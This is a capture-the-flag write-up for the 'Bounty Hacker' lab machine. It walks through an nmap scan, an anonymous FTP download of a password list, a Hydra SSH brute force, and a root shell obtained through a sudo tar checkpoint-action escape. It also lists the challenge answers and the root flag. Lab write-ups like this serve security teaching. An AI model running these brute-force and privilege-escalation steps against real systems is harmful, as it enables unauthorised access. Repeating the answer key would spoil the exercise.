# Bounty Hacker
Difficulty: Easy

---

1. Find open ports on the machine
	I just quickly ran NMAP service version and script scans on tttthe target.  
```
$ nmap -Pn -sV -sC 10.48.183.69 
```

Output (without -sC):
```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
```

I found that there is ftp and http services are running on the machine so i quickly opened the website on my browse, but there was nothing useful to test on, just some info about the machine and all. 

NMAP (-sC) output:
```
21/tcp open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
```

From the nmap scan i found that the ftp server allows Anonymous login, i tried to do so and got the ftp access.
```
$ ftp 10.48.183.69 
```

On the ftp shell i ran `ls -l` and found two files
```
locks.txt
task.txt
```

I quickly downloaded them to my machine.
```
$ get locks.txt task.txt
```

```
$ cat locks.txt

rEddrAGON
ReDdr4g0nSynd!cat3
Dr@gOn$yn9icat3
R3DDr46ONSYndIC@Te
ReddRA60N
R3dDrag0nSynd1c4te
dRa6oN5YNDiCATE
ReDDR4g0n5ynDIc4te
R3Dr4gOn2044
RedDr4gonSynd1cat3
R3dDRaG0Nsynd1c@T3
Synd1c4teDr@g0n
reddRAg0N
REddRaG0N5yNdIc47e
Dra6oN$yndIC@t3
4L1mi6H71StHeB357
rEDdragOn$ynd1c473
DrAgoN5ynD1cATE
ReDdrag0n$ynd1cate
Dr@gOn$yND1C4Te
RedDr@gonSyn9ic47e
REd$yNdIc47e
dr@goN5YNd1c@73
rEDdrAGOnSyNDiCat3
r3ddr@g0N
ReDSynd1ca7e
rEddrAGON
ReDdr4g0nSynd!cat3
Dr@gOn$yn9icat3
R3DDr46ONSYndIC@Te
ReddRA60N
R3dDrag0nSynd1c4te
dRa6oN5YNDiCATE
ReDDR4g0n5ynDIc4te
R3Dr4gOn2044
RedDr4gonSynd1cat3
R3dDRaG0Nsynd1c@T3
Synd1c4teDr@g0n
reddRAg0N
REddRaG0N5yNdIc47e
Dra6oN$yndIC@t3
4L1mi6H71StHeB357
rEDdragOn$ynd1c473
DrAgoN5ynD1cATE
ReDdrag0n$ynd1cate
Dr@gOn$yND1C4Te
RedDr@gonSyn9ic47e
REd$yNdIc47e
dr@goN5YNd1c@73
rEDdrAGOnSyNDiCat3
r3ddr@g0N
ReDSynd1ca7e
```

These are passwords.

```
$ cat  task.txt 
1.) Protect Vicious.
2.) Plan for Red Eye pickup on the moon.

-lin
```

We now know a user on the system - lin. 

2. Who wrote the task list?
	Ans: lin


Now, we have both a username and a list of possible passwords, we can try brute force the SSH too gain access.

I used Hydra for brute force:
```
$ hydra -l lin -P locks.txt 10.48.183.69 ssh

[DATA] max 16 tasks per 1 server, overall 16 tasks, 26 login tries (l:1/p:26), ~2 tries per task
[DATA] attacking ssh://10.48.183.69:22/
[22][ssh] host: 10.48.183.69   login: lin   password: ########
```
``
Now i have the password for the user lin, so logged in using SSH:
```
$ ssh lin@10.48.183.69 
```

3. What service can you bruteforce with the text file found?
	Ans: SSH


4. What is the users password?
	Ans: RedDr4gonSynd1cat3

There we go, we are in...
```
$ ls -l 
$ cat user.txt

thm{flag_connntent} //dummy flag
```


5. user.txt?
	Ans: the user flag

Now, i had to escalate my permission to root so i can get the root flag. so i tried running `sudo -l` and it asked password for the current user lin, i entered the password that i got from hydra.

```
$ sudo -l
[sudo] password for lin: 
Matching Defaults entries for lin on ip-10-48-183-69:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User lin may run the following commands on ip-10-48-183-69:
    (root) /bin/tar
```

Now i know that i can run tar on sudo without password, i then ran:
```
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

And there we go, i got the root shell 
```
# cat root.txt
THM{80UN7Y_h4cK3r}
```

Enjoy......